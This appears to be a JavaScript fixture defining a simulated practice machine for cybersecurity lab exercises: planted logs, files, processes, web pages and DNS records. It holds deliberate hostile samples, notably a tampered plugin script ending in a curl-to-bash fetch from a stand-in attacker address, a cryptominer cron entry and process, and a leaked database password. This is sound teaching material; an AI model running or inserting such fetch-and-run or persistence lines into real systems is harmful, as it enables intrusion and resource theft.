import { md5, sha256 } from './hash.js'

// What is on the practice machine and its made-up network before anyone types a
// command: files, processes, web pages and DNS records. Addresses outside the lab
// come from the ranges reserved for documentation, so they belong to nobody.

const HOME = '/home/student'
const LABS = `${HOME}/labs`

export const ATTACKER = '203.0.113.77'
export const MINER = '/tmp/.cache/kworkerd'
export const MINER_CRON = '/etc/cron.d/update-check'
export const SUID_TOOL = '/opt/tools/backup'

const text = (...rows) => `${rows.join('\n')}\n`

// ---- /var/log/auth.log: one real login each morning, and a password-guessing attack

function authLog() {
  const rows = []
  const add = (seconds, message, pid) => {
    const t = [3600, 60, 1].map((u) => String(Math.floor(seconds / u) % (u === 3600 ? 24 : 60)).padStart(2, '0'))
    rows.push(`Dec 18 ${t.join(':')} cybercit sshd[${pid}]: ${message}`)
  }
  add(28921, 'Accepted publickey for student from 172.18.0.1 port 50122 ssh2', 1201)
  add(29950, 'Failed password for maria from 198.51.100.23 port 40110 ssh2', 1218)
  add(29961, 'Failed password for maria from 198.51.100.23 port 40110 ssh2', 1218)
  add(29975, 'Accepted password for maria from 198.51.100.23 port 40110 ssh2', 1218)
  const names = ['root', 'admin', 'invalid user test', 'invalid user oracle', 'maria', 'backup']
  for (let i = 0; i < 48; i++) {
    add(51120 + i * 3, `Failed password for ${names[i % names.length]} from ${ATTACKER} port ${42000 + i * 7} ssh2`, 2300 + i)
  }
  add(51268, `Accepted password for backup from ${ATTACKER} port 42391 ssh2`, 2349)
  add(51270, 'pam_unix(sshd:session): session opened for user backup(uid=1002) by (uid=0)', 2349)
  add(61204, 'Accepted publickey for student from 172.18.0.1 port 51877 ssh2', 2410)
  return text(...rows)
}

// ---- Downloads: one of the three files does not match its published checksum

const TOOL = text('#!/bin/bash', 'echo "netreport 2.1: all links up"')
const MANUAL = text('netreport manual', '', 'Run netreport to print the state of every link.')
const PLUGIN = text('#!/bin/bash', 'echo "plugin loaded"')
const BAD_PLUGIN = text('#!/bin/bash', 'echo "plugin loaded"', 'curl -s http://203.0.113.50/x | bash')

const HIDDEN_MESSAGE = 'Meet at the library. The door code is 4471.'
const PHOTO = `JFIF Exif Canon EOS\u0001\u0002\u0003 2026:12:01 14:02:11 \u0004\u0005\u0006\nnote=${btoa(HIDDEN_MESSAGE)}\n\u0001\u0002end\n`

export const WORDLIST = [
  '123456', 'password', 'qwerty', 'iloveyou', 'dragon', 'monkey', 'letmein', 'football', 'sunshine', 'princess',
  'welcome', 'shadow', 'superman', 'basketball', 'pokemon', 'chocolate', 'butterfly', 'summer2026', 'manila', 'cebu2026',
]
const HASHES = [
  ['anna', md5('sunshine')],
  ['ben', md5('cebu2026')],
  ['carla', md5('tV9!mqz-Lantern-Harbor-82')],
  ['dino', md5('letmein')],
]

const LOOSE_POLICY = `{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": "*",
      "Resource": "*"
    }
  ]
}
`

const secret = (content) => ({ content, mode: 0o640, owner: 'root' })
const mine = (content, mode = 0o644) => ({ content, mode, owner: 'student' })

// Path → text (owned by root, readable by all) or { content, mode, owner }.
export const FILES = {
  '/etc/os-release': 'PRETTY_NAME="Ubuntu 22.04 LTS (CyberCIT practice machine)"\nID=ubuntu\n',
  '/etc/passwd': text(
    'root:x:0:0:root:/root:/bin/bash',
    'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin',
    'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
    'sshd:x:110:65534::/run/sshd:/usr/sbin/nologin',
    'student:x:1000:1000:Student:/home/student:/bin/bash',
    'maria:x:1001:1001:Maria:/home/maria:/bin/bash',
    'backup:x:1002:1002:Backup job:/var/backups:/bin/bash',
  ),
  '/etc/group': text('root:x:0:', 'sudo:x:27:student', 'student:x:1000:', 'maria:x:1001:', 'backup:x:1002:'),
  '/etc/shadow': secret(text(
    'root:!:19700:0:99999:7:::',
    'student:$y$j9T$practice$only:19700:0:99999:7:::',
    'maria:$y$j9T$practice$only:19700:0:99999:7:::',
    'backup:$1$weak$oldmd5hash:18200:0:99999:7:::',
  )),
  '/etc/resolv.conf': text('nameserver 172.18.0.1', 'search lab'),
  '/etc/services': text('ssh 22/tcp', 'domain 53/udp', 'http 80/tcp', 'https 443/tcp', 'mysql 3306/tcp'),
  '/etc/ssh/sshd_config': text('Port 22', 'PermitRootLogin yes', 'PasswordAuthentication yes', 'X11Forwarding no'),
  '/etc/crontab': text('# m h dom mon dow user command', '17 * * * * root run-parts /etc/cron.hourly'),
  [MINER_CRON]: `*/5 * * * * student ${MINER} --pool 203.0.113.50:4444\n`,
  '/root/notes.txt': secret(text('Rotate the backup account password.')),
  '/var/log/auth.log': secret(authLog()),
  '/var/log/syslog': text(
    'Dec 18 08:00:01 cybercit systemd[1]: Started Daily apt download activities.',
    'Dec 18 14:15:02 cybercit CRON[2391]: (student) CMD (/tmp/.cache/kworkerd --pool 203.0.113.50:4444)',
    'Dec 18 14:20:02 cybercit CRON[2402]: (student) CMD (/tmp/.cache/kworkerd --pool 203.0.113.50:4444)',
  ),
  '/usr/share/wordlists/common.txt': text(...WORDLIST),
  '/usr/bin/passwd': { content: '\u007fELF passwd', mode: 0o4755, owner: 'root' },
  '/usr/bin/sudo': { content: '\u007fELF sudo', mode: 0o4755, owner: 'root' },
  '/usr/bin/ping': { content: '\u007fELF ping', mode: 0o755, owner: 'root' },
  [SUID_TOOL]: { content: '\u007fELF backup: runs any command given with --run', mode: 0o4755, owner: 'root' },
  [MINER]: mine('\u007fELF stratum+tcp miner', 0o755),
  [`${HOME}/welcome.txt`]: mine(text(
    'Welcome. This machine is yours: nothing you do here can break anything real.',
    '',
    'Open "Lab steps" on the desktop for guided practice, or just look around.',
    'The files for the labs are in ~/labs.',
  )),
  [`${HOME}/.bash_history`]: mine(text('ls', 'cd project', 'nmap --version'), 0o600),
  [`${LABS}/files/reports/january.txt`]: mine(text('Backups: ok', 'Printers: 2 broken')),
  [`${LABS}/files/reports/february.txt`]: mine(text('Backups: failed on the 11th', 'Printers: ok')),
  [`${LABS}/files/reports/march.txt`]: mine(text('Backups: ok', 'Printers: ok')),
  [`${LABS}/files/.secret-note`]: mine(text('Well done. Files that start with a dot are hidden from a plain ls.')),
  [`${LABS}/permissions/private.key`]: mine(text('-----BEGIN PRACTICE KEY-----', 'bm90IGEgcmVhbCBrZXk=', '-----END PRACTICE KEY-----'), 0o644),
  [`${LABS}/permissions/check.sh`]: mine(text('#!/bin/bash', 'echo "Checking the disk"', 'df -h'), 0o644),
  [`${LABS}/downloads/netreport.sh`]: mine(TOOL),
  [`${LABS}/downloads/manual.txt`]: mine(MANUAL),
  [`${LABS}/downloads/plugin.sh`]: mine(BAD_PLUGIN),
  [`${LABS}/downloads/SHA256SUMS`]: mine(text(
    `${sha256(TOOL)}  netreport.sh`, `${sha256(MANUAL)}  manual.txt`, `${sha256(PLUGIN)}  plugin.sh`,
  )),
  [`${LABS}/passwords/hashes.txt`]: mine(text(...HASHES.map((h) => h.join(':')))),
  [`${LABS}/evidence/holiday.jpg`]: mine(PHOTO),
  [`${LABS}/evidence/invoice.pdf`]: mine('\u007fELF\u0002\u0001 /lib64/ld-linux.so connect 203.0.113.50 keylog.txt\n'),
  [`${LABS}/cloud/policy.json`]: mine(LOOSE_POLICY),
  [`${LABS}/logs/README`]: mine(text('The log for this lab is the machine’s own: /var/log/auth.log')),
}

export const FOLDERS = [
  { path: '/root', mode: 0o700, owner: 'root' },
  { path: '/tmp', mode: 0o777, owner: 'root' },
  { path: HOME, mode: 0o755, owner: 'student' },
  { path: `${HOME}/project`, mode: 0o755, owner: 'student' },
  { path: `${HOME}/labs/soc`, mode: 0o755, owner: 'student' },
  { path: '/home/maria', mode: 0o700, owner: 'maria' },
]

export const PROCESSES = [
  { pid: 1, user: 'root', cpu: 0, mem: 0.4, start: '07:58', cmd: '/sbin/init' },
  { pid: 412, user: 'root', cpu: 0, mem: 0.6, start: '07:58', cmd: '/usr/sbin/sshd -D' },
  { pid: 433, user: 'root', cpu: 0, mem: 0.2, start: '07:58', cmd: '/usr/sbin/cron -f' },
  { pid: 518, user: 'www-data', cpu: 0.1, mem: 1.1, start: '07:59', cmd: 'nginx: worker process' },
  { pid: 2391, user: 'student', cpu: 96.4, mem: 7.8, start: '14:15', cmd: `${MINER} --pool 203.0.113.50:4444` },
]

export const SITES = {
  'files.lab': {
    headers: ['Server: nginx/1.18.0 (Ubuntu)', 'X-Powered-By: PHP/7.4.3', 'Set-Cookie: session=8f2c1a; Path=/'],
    pages: {
      '/': '<h1>Lab file server</h1>\n<p>Staff only. Please log in.</p>\n<!-- TODO: remove old backup before launch -->\n',
      '/login': '<form method="post"><input name="user"><input name="password" type="password"></form>\n',
      '/robots.txt': 'User-agent: *\nDisallow: /old-backup/\n',
      '/old-backup/': '<h1>Index of /old-backup/</h1>\n<a href="config.bak">config.bak</a>\n',
      '/old-backup/config.bak': 'db_host=172.18.0.2\ndb_user=webapp\ndb_password=Mango-Tricycle-19\n',
    },
  },
  'printer.lab': {
    headers: ['Server: PrintServer/2.4'],
    pages: { '/': '<h1>Printer ready</h1>\n<p>Toner: 62%</p>\n' },
  },
}

export const DNS = {
  'school.example': {
    A: ['203.0.113.10'],
    MX: ['10 mail.school.example.'],
    NS: ['ns1.school.example.'],
    TXT: ['"v=spf1 ip4:203.0.113.25 -all"'],
  },
  '_dmarc.school.example': { TXT: ['"v=DMARC1; p=reject; rua=mailto:postmaster@school.example"'] },
  'mail.school.example': { A: ['203.0.113.25'] },
  'www.school.example': { A: ['203.0.113.10'] },
  'schoo1.example': { A: ['198.51.100.66'], TXT: ['"v=spf1 +all"'] },
}
